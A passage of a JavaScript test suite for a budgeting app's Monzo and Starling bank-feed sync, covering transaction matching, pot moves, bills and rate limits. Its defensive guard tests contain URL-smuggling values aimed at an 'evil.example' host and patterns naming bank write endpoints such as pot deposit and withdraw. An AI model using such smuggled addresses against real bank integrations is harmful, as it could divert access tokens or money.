  const G = bankEnv(); G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starling});
  NOW += 40 * 86400000;
  starling.feed = feed0.concat([sfi("sfi-v9", B.addDays("2026-11-17", 2), 1234, "OUT", {counterPartyName: "Garden Centre", spendingCategory: "HOME"})]);
  const st = JSON.parse(G.env.props.BANK_STATUS_sophie); st.lastSync = NOW - 39 * 86400000; G.env.props.BANK_STATUS_sophie = JSON.stringify(st);
  G.c.bankPoll();
  ok("V9: a payment from the start of a long gap still comes in", grow(G, "transactions").some(r => r.id === "bk-starling-sfi-v9"));
  starling.feed = feed0;
}
{
  // W1: £20 to a friend two days before the £20 phone bill. The bill is the payment most like it (the nearer day, or
  // the same name), so the friend's £20 comes in as a payment and the bill's own payment doesn't (before, the friend's
  // came first in date order, was taken for the bill and lost, and the bill came in as spending)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = [mtx("tx_w1friend", "2026-11-03", -2000, {counterparty: {name: "SAM SMITH"}, category: "general"}),
    mtx("tx_w1dd", "2026-11-05", -2000, {counterparty: {name: "EE LIMITED"}, description: "EE LIMITED", category: "bills"}),
    mtx("tx_w1pal", "2026-12-02", -2000, {counterparty: {name: "ALEX JONES"}, category: "general"}),
    mtx("tx_w1card", "2026-12-04", -2000, {merchant: merchant("Phone Co", "bills"), category: "bills"})];
  NOW = RealDate.parse("2026-12-10T12:00:00Z");
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const ids = grow(G, "transactions").filter(r => /^bk-/.test(r.id) && r.deleted !== true).map(r => r.id).sort();
  ok("W1: a payment of the same amount just before a bill isn't taken for it", ids.join() === "bk-monzo-tx_w1friend,bk-monzo-tx_w1pal", ids);
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
}
{
  // W2: Ethan checks the bank's Tesco payment as food straight away, then logs the shop in Peckish, which posts it. It's
  // the same shop: linked, keeping what he said it was for, and the bank's copy goes, so the food budget doesn't count
  // it twice. One checked as something else, or one he logs by hand after checking (cash, more likely), stays its own
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  monzo.txns.push(mtx("tx_w2", "2026-11-17", -3810, {merchant: merchant("Tesco", "groceries"), category: "groceries", time: "11:01:00"}),
    mtx("tx_w2fun", "2026-11-17", -2400, {merchant: merchant("Lidl", "groceries"), category: "groceries", time: "11:02:00"}),
    mtx("tx_w2hand", "2026-11-17", -450, {merchant: merchant("Greggs", "eating_out"), category: "eating_out", time: "11:03:00"}));
  NOW += 15 * 60000; G.c.bankPoll();
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_w2", budget: "e-food-b", split: "half", review: false}},
    {op: "put", table: "transactions", row: {id: "bk-monzo-tx_w2fun", budget: "e-fun", review: false}},
    {op: "put", table: "transactions", row: {id: "bk-monzo-tx_w2hand", budget: "e-fun", review: false}}]});
  const pk = JSON.parse(Buffer.from(G.call({key: G.kE, action: "app.link", app: "peckish"}).link.split("#connect=")[1], "base64url").toString()).k;
  const shop = (id, amount, note) => ({op: "put", table: "transactions", row: {id: id, date: "2026-11-17", person: "ethan", amount: amount, budget: "e-food-b", account: "", split: "", note: note, source: "peckish"}});
  G.call({key: pk, ops: [shop("t-pk-w2", 36, "Tesco (Peckish)"), shop("t-pk-w2fun", 24, "Lidl (Peckish)")]});
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "app-w2hand", date: "2026-11-17", person: "ethan", amount: 4.5, budget: "e-fun", account: "e-main", note: "Greggs", source: "app"}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  const r = (id) => grow(G, "transactions").find(x => x.id === id) || {};
  const live = (id) => grow(G, "transactions").filter(x => (x.id === "bk-monzo-" + id || x.bankId === id) && x.deleted !== true).map(x => x.id);
  ok("W2: a Peckish shop posted after the bank's copy was checked as food is linked to it", live("tx_w2").join() === "t-pk-w2" && r("bk-monzo-tx_w2").deleted === true && r("t-pk-w2").amount === 38.1, live("tx_w2"));
  ok("W2: and keeps what Ethan said it was for", r("t-pk-w2").review === false && r("t-pk-w2").budget === "e-food-b" && r("t-pk-w2").split === "half", r("t-pk-w2"));
  ok("W2: one checked as something else, or logged by hand after checking, is left as it is", live("tx_w2fun").join() === "bk-monzo-tx_w2fun" && !r("t-pk-w2fun").bankId && live("tx_w2hand").join() === "bk-monzo-tx_w2hand" && !r("app-w2hand").bankId);
}
{
  // W3: linking one logged after the bank had it is two writes (link it, take the bank's copy off). If the sheet can't
  // make the second, the next read takes the bank's copy off, so the payment isn't counted twice for good
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  monzo.txns.push(mtx("tx_w3", "2026-11-17", -1234, {merchant: merchant("Corner Shop", "groceries"), category: "groceries", time: "11:05:00"}));
  NOW += 15 * 60000; G.c.bankPoll();
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "app-w3", date: "2026-11-17", person: "ethan", amount: 12.34, budget: "e-food-b", account: "e-main", note: "Corner Shop", source: "app"}}]});
  const real = G.c.applyOne_; let hic = 1;
  G.c.applyOne_ = function (p, op) { if (op && op.row && op.row.id === "bk-monzo-tx_w3" && op.row.deleted && hic-- > 0) throw new Error("Service Spreadsheets failed"); return real.apply(this, arguments); };
  NOW += 15 * 60000; G.c.bankPoll();
  const live = () => grow(G, "transactions").filter(r => (r.id === "bk-monzo-tx_w3" || r.bankId === "tx_w3") && r.deleted !== true).map(r => r.id);
  ok("W3: the write that didn't go", hic === 0 && live().length === 2, live());
  NOW += 15 * 60000; G.c.bankPoll();
  G.c.applyOne_ = real;
  ok("W3: the next read leaves one row for the payment", live().join() === "app-w3", live());
}
{
  // W4: a second move into the bills pot the same week, of about the planned amount: it's a move of its own, not lost
  // as "already ticked" (in a later read), nor counted as one with the payday tick (in the same read)
  freshMonzo(); NOW = RealDate.parse("2026-11-03T12:00:00Z"); monzo.txns = monzoData(planned).filter(t => t.created < "2026-11-03");
  monzo.txns.push(mtx("tx_w4same", "2026-10-31", -Math.round(planned.food * 100), {description: "pot_food", category: "savings", metadata: {pot_id: "pot_food"}}));
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main", pot_bills: "e-bills", pot_food: "e-food"});
  monzo.txns.push(mtx("tx_w4", "2026-11-03", -Math.round(planned.bills * 100), {description: "pot_bills", category: "savings", metadata: {pot_id: "pot_bills"}, time: "11:00:00"}));
  NOW += 15 * 60000; G.c.bankPoll();
  const mv = (id) => grow(G, "moves").find(m => m.id === "bk-monzo-" + id) || {};
  ok("W4: a second payday-sized move in a later read comes in", mv("tx_w4").to === "e-bills" && mv("tx_w4").key === "bank:tx_w4" && mv("tx_potbills").key === "pay:2026-10-29:e-bills", [mv("tx_w4"), mv("tx_potbills").key]);
  ok("W4: and one in the same read isn't counted as the same tick", mv("tx_w4same").key === "bank:tx_w4same" && mv("tx_potfood").key === "pay:2026-10-29:e-food", [mv("tx_w4same").key, mv("tx_potfood").key]);
  const dups = B.load((() => { G.c.CACHE_ = {}; return G.c.allTables_(); })(), "2026-11-03").moves.filter(m => m.dup).map(m => m.id);
  ok("W4: so both reach the pot (neither is set aside as a copy)", dups.length === 0, dups);
}
{
  // W5: a first import in parts, where the part after the pay is only a day or two long: the part after that still
  // weighs the pay the first part saw, so a pay-sized payment in a few days later can't take its place
  freshMonzo(); NOW = RealDate.parse("2027-01-20T12:00:00Z");
  const hm = (i) => String(10 + Math.floor(i / 60)).padStart(2, "0") + ":" + String(i % 60).padStart(2, "0") + ":00";
  const hist = []; for (let i = 0; i < 99; i++) hist.push(mtx("tx_w5a" + String(i).padStart(3, "0"), B.addDays("2026-09-01", Math.floor(i / 2)), -300, {merchant: merchant("Cafe", "eating_out"), category: "eating_out"}));
  const mid = []; for (let i = 0; i < 100; i++) mid.push(mtx("tx_w5b" + String(i).padStart(3, "0"), i < 50 ? "2026-10-29" : "2026-10-30", -200, {merchant: merchant("Shop", "shopping"), category: "shopping", time: hm(i)}));
  monzo.txns = hist.concat([mtx("tx_w5pay", "2026-10-29", 239000, {counterparty: {name: "PAYROLL LTD"}, category: "income", time: "06:00:00"})], mid,
    [mtx("tx_w5big", "2026-11-01", 200000, {counterparty: {name: "OLD SAVINGS CO"}, category: "general"}), mtx("tx_w5after", "2026-11-05", -500, {merchant: merchant("Cafe", "eating_out"), category: "eating_out"})]);
  const G = bankEnv(); G.c.BANK_MAX_PAGES_ = 1;
  connectMonzo(G); let n = 0;
  while (n++ < 8 && G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports")) { NOW += 60000; G.c.bankPendingImports(); }
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan), px = grow(G, "exceptions").find(x => x.id === "x-e-pay-2026-10-29-bank-ethan");
  ok("W5: read in three parts or more", st.fullDone && n > 2 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_w5after"), {n, fullDone: st.fullDone});
  ok("W5: the pay keeps its payday across a short part", px && px.amount === 2390, px);
  G.c.BANK_MAX_PAGES_ = 300;
}
{
  // X1: two Tesco trips three days apart, Monday's already checked as food. Thursday's shop, posted by Peckish, is
  // Thursday's payment, whether the bank brings that in the same read or had it already: Monday's checked payment
  // isn't moved onto it (before, it came first in date order and took the shop, its amount and its date)
  const run = (thuFirst) => {
    freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
    const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
    monzo.txns.push(mtx("tx_x1mon", "2026-11-14", -1200, {merchant: merchant("Tesco", "groceries"), category: "groceries"}));
    NOW += 15 * 60000; G.c.bankPoll();
    G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_x1mon", budget: "e-food-b", split: "half", review: false}}]});
    monzo.txns.push(mtx("tx_x1thu", "2026-11-17", -1050, {merchant: merchant("Tesco", "groceries"), category: "groceries", time: "11:30:00"}));
    if (thuFirst) { NOW += 15 * 60000; G.c.bankPoll(); }
    const pk = JSON.parse(Buffer.from(G.call({key: G.kE, action: "app.link", app: "peckish"}).link.split("#connect=")[1], "base64url").toString()).k;
    G.call({key: pk, ops: [{op: "put", table: "transactions", row: {id: "t-pk-x1", date: "2026-11-17", person: "ethan", amount: 10, budget: "e-food-b", account: "", split: "", note: "Tesco (Peckish)", source: "peckish"}}]});
    NOW += 15 * 60000; G.c.bankPoll();
    const r = (id) => grow(G, "transactions").find(x => x.id === id) || {};
    return {pk: r("t-pk-x1"), mon: r("bk-monzo-tx_x1mon"), thu: r("bk-monzo-tx_x1thu")};
  };
  let x = run(false);
  ok("X1: Thursday's Peckish shop is Thursday's payment, not Monday's checked one", x.pk.bankId === "tx_x1thu" && x.pk.amount === 10.5 && x.mon.deleted !== true && x.mon.amount === 12 && x.mon.split === "half" && !x.thu.id, x);
  x = run(true);
  ok("X1: also when the bank brought Thursday's in first", x.pk.bankId === "tx_x1thu" && x.mon.deleted !== true && x.thu.deleted === true, x);
}
{
  // X2: a one-off £300 to the household bills company the day before the bill (£420, it varies). Read alone, it's taken
  // for the bill, and the bank feed notes the bill came to £300. When the £430 direct debit comes in on the bill's day,
  // that's the bill (£430), and the £300 comes in as a payment: the £300 the feed noted itself doesn't make the one-off
  // look like the bill to the penny
  freshMonzo(); NOW = RealDate.parse("2026-10-31T12:00:00Z");
  monzo.txns = monzoData(planned).filter(t => t.created < "2026-10-31");
  monzo.txns.push(mtx("tx_x2oneoff", "2026-10-31", -30000, {counterparty: {name: "HOUSEHOLD BILLS LTD"}, category: "bills", time: "09:00:00"}));
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const ex = () => (grow(G, "exceptions").find(x => x.id === "x-e-flat-2026-11-01-bank-ethan") || {}).amount;
  const live = () => grow(G, "transactions").filter(r => /x2/.test(r.id) && r.deleted !== true).map(r => r.id).join();
  ok("X2: read alone, the one-off is taken for the bill", ex() === 300 && live() === "", [ex(), live()]);
  const bday = () => grow(G, "exceptions").filter(x => x.id === "x-e-flat-2026-11-01-bankday-ethan").map(x => (x.deleted === true ? "off:" : "") + x.newDate).join();
  ok("X2: and the bill is moved to the day before, when it seemed to go out", bday() === "2026-10-31", bday());
  NOW = RealDate.parse("2026-11-02T12:00:00Z"); monzo.txns.push(mtx("tx_x2dd", "2026-11-01", -43000, {counterparty: {name: "HOUSEHOLD BILLS LTD"}, category: "bills", time: "07:00:00"}));
  G.c.bankPoll();
  ok("X2: the direct debit that then comes in is the bill, and the one-off a payment", ex() === 430 && live() === "bk-monzo-tx_x2oneoff", [ex(), live()]);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("X2: and it stays that way", ex() === 430 && live() === "bk-monzo-tx_x2oneoff", [ex(), live()]);
  ok("X2: and the bill is back on its own day", bday() === "off:2026-10-31", bday());
}
{
  // X3: a Peckish shop has no account. Linked to a payment from an account mapped to something other than the main
  // account, it's that account's, as the bank's own copy would have been (not the main account's)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); G.call({key: G.kE, ops: [{op: "put", table: "accounts", row: {id: "e-joint", owner: "ethan", name: "Food account", kind: "main", order: 6}}]});
  connectMonzo(G, {acc_00009main: "e-joint"});
  monzo.txns.push(mtx("tx_x3", "2026-11-17", -2210, {merchant: merchant("Aldi", "groceries"), category: "groceries", time: "11:00:00"}));
  const pk = JSON.parse(Buffer.from(G.call({key: G.kE, action: "app.link", app: "peckish"}).link.split("#connect=")[1], "base64url").toString()).k;
  G.call({key: pk, ops: [{op: "put", table: "transactions", row: {id: "t-pk-x3", date: "2026-11-17", person: "ethan", amount: 22, budget: "e-food-b", account: "", split: "", note: "Aldi (Peckish)", source: "peckish"}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  const r = grow(G, "transactions").find(x => x.id === "t-pk-x3") || {};
  ok("X3: a linked Peckish shop is the paying account's", r.bankId === "tx_x3" && r.account === "e-joint", r);
}
{
  // X4: a pot's mapping taken off (deleted) in the sheet: mapping it again in Budgie works, rather than saving the
  // choice on a row that stays taken off (which every read ignores)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main", pot_bills: "e-bills"});
  const sh = G.env.sheets.settings, rowsS = grow(G, "settings"), m = rowsS.find(r => r.id === "ethan:bank.map.pot_bills"), head = sh.getRange(1, 1, 1, sh.getLastColumn()).getValues()[0];
  sh.getRange(m._row, head.indexOf("deleted") + 1).setValue(true);
  ok("X4: taken off, it's not mapped", G.call({key: G.kE, action: "bank.status"}).bank.accounts.find(a => a.extId === "pot_bills").mappedTo === null);
  G.call({key: G.kE, action: "bank.map", extId: "pot_bills", account: "e-bills"});
  ok("X4: mapped again, it is", G.call({key: G.kE, action: "bank.status"}).bank.accounts.find(a => a.extId === "pot_bills").mappedTo === "e-bills");
}
{
  // X5: a saving budget of Ethan's typed into the sheet with Sophie's LISA as its account puts her LISA in his payday
  // plan. His Moneybox payment of that amount still goes to his own LISA, never into hers
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned).filter(t => t.id !== "tx_moneybox");
  monzo.txns.push(mtx("tx_x5", "2026-10-30", -12300, {counterparty: {name: "Moneybox"}, category: "savings", description: "MONEYBOX"}));
  const G = bankEnv(t => { t.accounts.push({id: "s-lisa", owner: "sophie", name: "Sophie's LISA", kind: "lisa", order: 9}); t.budgets.push({id: "e-odd", person: "ethan", name: "Odd", amount: 123, mode: "saving", account: "s-lisa"}); });
  connectMonzo(G, {acc_00009main: "e-main"});
  const m = grow(G, "moves").find(x => x.id === "bk-monzo-tx_x5") || {};
  ok("X5: a Moneybox payment is only ever a move into your own account", m.to !== "s-lisa" && (!m.to || ["e-lisa", "e-isa"].indexOf(m.to) >= 0), m);
}
{
  // Y1: a penny is a penny. Matching allows a penny either way (a hand-logged £3.30 is the bank's £3.31), but what's
  // kept is the bank's amount: a pending payment that settles a penny different, a Peckish shop a penny off, a balance
  // that moved by a penny
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  monzo.txns.push(mtx("tx_y1hold", "2026-11-17", -1000, {merchant: merchant("Esso", "transport"), category: "transport", pending: true, time: "09:00:00"}));
  monzo.txns.push(mtx("tx_y1aldi", "2026-11-17", -2331, {merchant: merchant("Aldi", "groceries"), category: "groceries", time: "10:00:00"}));
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const pk = JSON.parse(Buffer.from(G.call({key: G.kE, action: "app.link", app: "peckish"}).link.split("#connect=")[1], "base64url").toString()).k;
  G.call({key: pk, ops: [{op: "put", table: "transactions", row: {id: "t-pk-y1", date: "2026-11-17", person: "ethan", amount: 23.3, budget: "e-food-b", account: "", split: "", note: "Aldi (Peckish)", source: "peckish"}}]});
  const h = monzo.txns.find(t => t.id === "tx_y1hold"); h.amount = -1001; h.settled = iso("2026-11-17", "11:00:00");
  monzo.balance.balance += 1;
  NOW += 15 * 60000; G.c.bankPoll();
  monzo.balance.balance -= 1;
  const r = (id) => grow(G, "transactions").find(x => x.id === id) || {};
  ok("Y1: a hold that settles a penny more is the penny more", r("bk-monzo-tx_y1hold").amount === 10.01, r("bk-monzo-tx_y1hold"));
  ok("Y1: a Peckish shop a penny off takes the bank's amount", r("t-pk-y1").bankId === "tx_y1aldi" && r("t-pk-y1").amount === 23.31, r("t-pk-y1"));
  ok("Y1: a balance a penny different is saved", (grow(G, "valuations").find(v => v.id === "bk-acc_00009main-2026-11-17") || {}).amount === 543.22, grow(G, "valuations").find(v => v.id === "bk-acc_00009main-2026-11-17"));
}
{
  // Y2: a payment you logged by hand the day before the bank's date (a late-night shop the bank dates after midnight)
  // is linked, and dated when the bank says, as the bank's own copy would have been: its date decides which pay period
  // and week it counts in
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  monzo.txns.push(mtx("tx_y2", "2026-11-17", -1475, {merchant: merchant("Late Shop", "shopping"), category: "shopping", time: "00:20:00"}));
  const G = bankEnv(t => { t.transactions.push({id: "app-y2", date: "2026-11-16", person: "ethan", amount: 14.75, budget: "e-fun", account: "e-main", note: "Late Shop", source: "app"}); });
  connectMonzo(G, {acc_00009main: "e-main"});
  const r = grow(G, "transactions").find(x => x.id === "app-y2") || {};
  ok("Y2: a linked payment takes the bank's date", r.bankId === "tx_y2" && r.date === "2026-11-17" && !grow(G, "transactions").some(x => x.id === "bk-monzo-tx_y2" && x.deleted !== true), r);
}
{
  // Y3: the one way out to a bank only knows the two banks' hosts: a host that's a built-in name isn't one of them
  const G = bankEnv();
  let threw = ""; try { G.c.bankHttp_("get", "https://constructor/x"); } catch (e) { threw = e.message; }
  ok("Y3: a host called like a built-in name is turned away", /only talks to Monzo and Starling/.test(threw), threw);
}
// ================= read only, always =================
const allowedPost = ["https://api.monzo.com/oauth2/token", "https://api.monzo.com/oauth2/logout"];
const bad = reqs.filter(r => { const u = new URL(r.url); return !(r.method === "get" || (r.method === "post" && allowedPost.indexOf(u.origin + u.pathname) >= 0)); });
ok("every request was a GET, except Monzo sign in, refresh and logout", reqs.length > 20 && bad.length === 0, bad);
ok("only Monzo and Starling were called", reqs.every(r => /^https:\/\/(api\.monzo\.com|api\.starlingbank\.com)\//.test(r.url)));
ok("nothing that moves money or writes", !reqs.some(r => /\/(pots\/[^/]+\/(deposit|withdraw)|feed$|attachment|transaction-receipts|webhooks|payments|transfers)/.test(new URL(r.url).pathname) && new URL(r.url).host === "api.monzo.com") && !reqs.some(r => new URL(r.url).host === "api.starlingbank.com" && r.method !== "get"));
ok("redirects aren't followed (a bearer token never goes elsewhere)", reqs.every(r => r.followRedirects === false));
const guard = (m, u) => { try { c.bankHttp_(m, u, {}); return false; } catch (e) { return /only/.test(e.message); } };
ok("the request guard refuses writes", guard("put", "https://api.monzo.com/pots/pot_bills/deposit") && guard("put", "https://api.monzo.com/pots/pot_bills/withdraw") && guard("post", "https://api.monzo.com/feed") &&
  guard("post", "https://api.monzo.com/webhooks") && guard("delete", "https://api.monzo.com/webhooks/x") && guard("post", "https://api.monzo.com/attachment/upload") && guard("put", "https://api.starlingbank.com/api/v2/payments/local/account/x/category/y") &&
  guard("post", "https://api.starlingbank.com/api/v2/identity/token") && guard("post", "https://api.monzo.com/oauth2/token/../../pots/x/deposit") && guard("post", "https://api.monzo.com/oauth2/tokenx"));
ok("but lets sign in and logout through", !guard("post", "https://api.monzo.com/oauth2/token") && !guard("post", "https://api.monzo.com/oauth2/logout") && !guard("get", "https://api.monzo.com/accounts"));
ok("and other hosts", guard("get", "https://evil.example/") && guard("get", "https://api.monzo.com.evil.example/x") && guard("get", "https://user@api.monzo.com/x") && guard("get", "http://api.monzo.com/accounts"));
// Q4: the whole address is checked, so a port or a user@ part can't send a bank key somewhere else
ok("Q4: an address that only starts like Monzo's is refused", guard("get", "https://api.monzo.com:443@evil.example/x") && guard("get", "https://api.monzo.com#@evil.example/") && guard("get", "https://api.monzo.com:8080/accounts") && guard("get", "https://api.monzo.com/x@evil.example") && !guard("get", "https://api.monzo.com/transactions?account_id=acc_1&since=2026-01-01T00%3A00%3A00.000Z&expand%5B%5D=merchant"));
// the code itself: one way out, and no write method anywhere
ok("BankFeeds.gs has a single UrlFetchApp.fetch", (SRC.match(/UrlFetchApp\.fetch\s*\(/g) || []).length === 1 && /function bankHttp_[\s\S]*?UrlFetchApp\.fetch/.test(SRC.slice(SRC.indexOf("function bankHttp_"), SRC.indexOf("function bankErr_"))));
const methods = (SRC.match(/bankHttp_\(\s*"([a-z]+)"/g) || []).map(m => m.match(/"([a-z]+)"/)[1]);
ok("every request in BankFeeds.gs is a GET or POST", methods.length >= 6 && methods.every(m => m === "get" || m === "post"), methods);
ok("BankFeeds.gs never names a write endpoint", !/\/(deposit|withdraw)\b|\/attachment|transaction-receipts|\/webhooks|payments\/local|"\/feed"/.test(SRC));
const posts = (SRC.match(/bankHttp_\(\s*"post"[^)]*/g) || []);
ok("the only POSTs are Monzo token and logout", posts.length >= 3 && posts.every(p => /MONZO_API_ \+ "\/oauth2\/(token|logout)"/.test(p)), posts);

// Q8: the tab the Monzo sign-in opens in can't reach back into Budgie (window.opener)
const APPJS = fs.readFileSync(path.join(__dirname, "../app.js"), "utf8");
ok("Q8: every tab Budgie opens for a bank sign-in drops its opener", (APPJS.match(/window\.open\(/g) || []).length === (APPJS.match(/window\.open\([^;]*\);\s*(\/\/[^\n]*\n\s*)?try \{ if \(w\) w\.opener = null; \}/g) || []).length);

// ================= review 2026-10-27 (1.4.12) =================
// V1: a pot move that's one To do asked for (to the same place, the same amount to the penny, within a week) takes that
// move's key, so To do counts it as done instead of asking again (and a tick in the app adding a second move); a move
// already saved under the bank's own key is given it too; one you'd already ticked in the app isn't added twice
{
  const tickPay = (t, p, d) => { const L0 = B.load(t, d), per = B.periodAt(L0, p, d); B.payday(L0, p, per).moves.forEach((m, i) => t.moves.push({id: "pm-" + p + d + i, date: per.start, person: p, from: m.from, to: m.to, amount: m.amount, key: "pay:" + per.start + ":" + m.to, updated: 1})); };
  const env = (more) => bankEnv(t => {
    tickPay(t, "ethan", "2026-10-29");
    t.transactions.push({id: "app-v1", date: "2026-11-16", person: "ethan", amount: 24.4, budget: "e-food-b", account: "e-main", note: "Tesco", source: "app", updated: 1});
    ["acc_main:e-main", "pot_food:e-food"].forEach(x => { const [e, a] = x.split(":"); t.settings.push({id: "ethan:bank.map." + e, person: "ethan", key: "bank.map." + e, value: a}); });
    if (more) more(t);
  });
  const open = G => { G.c.CACHE_ = {}; return B.todo(B.load(G.c.allTables_(), "2026-11-17"), "ethan", "2026-11-17").filter(x => x.type === "move").map(x => [x.from, x.to, x.amount]); };
  const read = id => ({provider: "monzo", accounts: [], txns: [{id: id, acc: "acc_main", date: "2026-11-17", amount: -24.4, pot: "pot_food", name: "", category: "savings"}]});
  const G1 = env();
  ok("V1: (To do asks for the £24.40 back from the Food pot)", JSON.stringify(open(G1)) === JSON.stringify([["e-food", "e-main", 24.4]]), open(G1));
  G1.c.bankApply_("ethan", read("tx_v1"), "", []);
  const m1 = rows(G1, "moves").filter(m => /^bk-/.test(m.id));
  ok("V1: the bank's move takes the To do move's key", m1.length === 1 && m1[0].key === "back:e-food-b:2026-10-29:e-main" && +m1[0].amount === 24.4, m1);
  ok("V1: and To do doesn't ask for it again", open(G1).length === 0, open(G1));
  NOW += 15 * 60000; G1.c.bankApply_("ethan", read("tx_v1"), "", []);
  ok("V1: reading it again leaves it as it is", rows(G1, "moves").filter(m => /^bk-/.test(m.id)).map(m => m.key).join() === "back:e-food-b:2026-10-29:e-main");
  // saved under the bank's own key by an older version: it's given the To do move's key
  const G2 = env(t => t.moves.push({id: "bk-monzo-tx_v2", date: "2026-11-17", person: "ethan", from: "e-food", to: "e-main", amount: 24.4, key: "bank:tx_v2", updated: 2, by: "bank"}));
  G2.c.bankApply_("ethan", read("tx_v2"), "", []);
  ok("V1: a move saved under the bank's key is given the To do move's key", rows(G2, "moves").filter(m => m.id === "bk-monzo-tx_v2").map(m => m.key).join() === "back:e-food-b:2026-10-29:e-main" && open(G2).length === 0, rows(G2, "moves").filter(m => /^bk-/.test(m.id)));
  // ticked in the app first, then made at the bank: the bank's copy isn't added
  const G3 = env(t => t.moves.push({id: "mv-app-v3", date: "2026-11-17", person: "ethan", from: "e-food", to: "e-main", amount: 24.4, key: "back:e-food-b:2026-10-29:e-main", updated: 2}));
  G3.c.bankApply_("ethan", read("tx_v3"), "", []);
  ok("V1: a move already ticked in the app isn't added a second time", rows(G3, "moves").filter(m => /^bk-/.test(m.id)).length === 0);
  // a move of a different amount is the bank's own, as before
  const G4 = env();
  G4.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: [{id: "tx_v4", acc: "acc_main", date: "2026-11-17", amount: -20, pot: "pot_food", name: "", category: "savings"}]}, "", []);
  ok("V1: a move that isn't one To do asked for keeps the bank's key", rows(G4, "moves").filter(m => /^bk-/.test(m.id)).map(m => m.key).join() === "bank:tx_v4");
}

// ================= Starling: "slow down" while connecting =================
{
  const G = bankEnv();
  starling.rateN = 2; starling.rateAfter = "1";
  const r = G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starling});
  const st = G.call({key: G.kS, action: "bank.status"}).bank;
  ok("W1: a short slow-down while connecting is waited out, and the first read still finishes", r.ok && !r.note && st.connected && st.lastSync > 0 && !st.lastError && starling.rateN === 0, {r, st, left: starling.rateN});
  starling.rateN = 0;
  // an old account: the first read goes back about 400 days, not all the way (far fewer requests)
  const before = reqs.length, made = starling.accounts[0].createdAt;
  starling.accounts[0].createdAt = "2019-01-01T09:00:00.000Z";
  const G2 = bankEnv();
  G2.call({key: G2.kS, action: "bank.starling.setToken", token: SECRET.starling});
  starling.accounts[0].createdAt = made;
  const mins = reqs.slice(before).filter(q => /transactions-between/.test(q.url)).map(q => new URL(q.url).searchParams.get("minTransactionTimestamp")).sort();
  ok("W2: the first read of an old account goes back about 400 days", mins.length > 0 && mins.length <= 5 && new RealDate(mins[0]).getTime() >= NOW - 401 * 86400000, mins);
  // a longer slow-down: tried again after 5 minutes (Starling's limit is short), not 30
  const G3 = bankEnv();
  starling.rate = true;
  G3.call({key: G3.kS, action: "bank.starling.setToken", token: SECRET.starling});
  starling.rate = false;
  const st3 = JSON.parse(G3.env.props.BANK_STATUS_sophie);
  ok("W3: a longer slow-down from Starling is tried again after 5 minutes", /slow down/.test(st3.lastError) && st3.backoffUntil - NOW >= 4 * 60000 && st3.backoffUntil - NOW <= 5 * 60000 + 5000, st3.backoffUntil - NOW);
}

// Monzo's bills pot, as Ethan's real feed shows it: a bill paid from the pot is two payments in the account's feed at
// the same moment, for the same amount. The pot's withdrawal (money into the account), then the bill: a direct debit
// names the pot (bills_pot_id); one Monzo pays itself (Monzo Max) doesn't, and only the withdrawal ties it to the pot.
const billsWd = (id, date, minor, by, time) => mtx(id, date, minor, {scheme: "uk_retail_pot", category: "transfers", description: "pot_0000AbCdEfGhIjKlMn0001", time: time || "06:00:00",
  metadata: {pot_id: "pot_bills", pot_account_id: "acc_00009potbills", pot_withdrawal_id: "potwd_" + id, trigger: "committed_sp", triggered_by: by}});
const billsDD = (id, date, minor, name, time) => mtx(id, date, -minor, {scheme: "bacs", category: "bills", merchant: merchant(name, "bills"), counterparty: {name: name}, time: time || "06:00:00",
  metadata: {bacs_direct_debit_instruction_id: "ddi_" + id, subscription_id: "sub_" + id, bills_pot_id: "pot_bills"}});
const monzoPaid = (id, date, minor, desc, time) => mtx(id, date, -minor, {scheme: "monzo_paid", category: "bills", description: desc, time: time || "06:00:00", metadata: {matches_billsback_bill_definition: "true"}});
{
  // BP: the bills pot's payments, flat bills or not. A planned bill paid by direct debit from the pot (car insurance,
  // £15.94 on the 26th from the Bills pot): the plan takes it from the pot, so the withdrawal is no move as well. Monzo
  // Max, paid by Monzo from the pot and not planned: a payment from the pot (asked about), and no move. A pot
  // withdrawal for something else (no bill trigger) next to a card payment of the same amount stays a move.
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat(
    billsWd("tx_bp_inswd", "2026-10-26", 1594, "direct-debit", "07:12:03"), billsDD("tx_bp_ins", "2026-10-26", 1594, "Cma Bode Insurance", "07:12:03"),
